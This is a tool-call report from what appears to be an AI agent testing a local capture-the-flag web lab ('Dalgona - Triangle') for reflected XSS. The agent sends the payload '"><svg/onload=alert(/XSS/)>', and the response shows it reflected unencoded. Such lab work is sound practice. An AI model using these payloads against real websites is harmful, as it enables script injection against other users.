# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Call ID**: 3ENyAj72EnPJqozhU4hoO1vgLy9

## Parameters

Parameter generation took **1.18s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "url": "http://127.0.0.1:32809/page",
    "method": "GET",
    "query-params": "name=\"><svg/onload=alert(/XSS/)>",
    "keyword": "onload",
    "show-request": "yes",
    "timeout": 10,
    "redirect-times": 0
  },
  "call_expectations": "~3s, 验证闭合双引号后的SVG payload是否完整反射且未被额外编码"
}
``````````

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: onload
method: GET
query-params: name="><svg/onload=alert(/XSS/)>
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32809/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32809/page)
[info] request packet (227 bytes):
GET /page?name=%22%3E%3Csvg%2Fonload%3Dalert%28%2FXSS%2F%29%3E HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32809 is open
[info] dns: 205ns, connect: 203.504µs, server: 195.929211ms, total: 196.670814ms
[info] response: HTTP/1.0 200 OK (body size: 927)
[info] request packet [size:227] saved to /home/djx/yakit-projects/temp/http-request-1591451500.txt
[info] response packet [size:1082] saved to /home/djx/yakit-projects/temp/http-response-1507829454.txt
[info] response packet (1082 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:39:45 GMT
Content-Length: 927


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><svg/onload=alert(/XSS/)>">
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: onload
[info] keyword match:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value=""><svg/onload=alert(/XSS/)>">
                                                                                                      ^~~~~~~              
  24 |                 </form>
  25 |             </div>
  26 |         </div>

``````````

## STDERR

(empty)
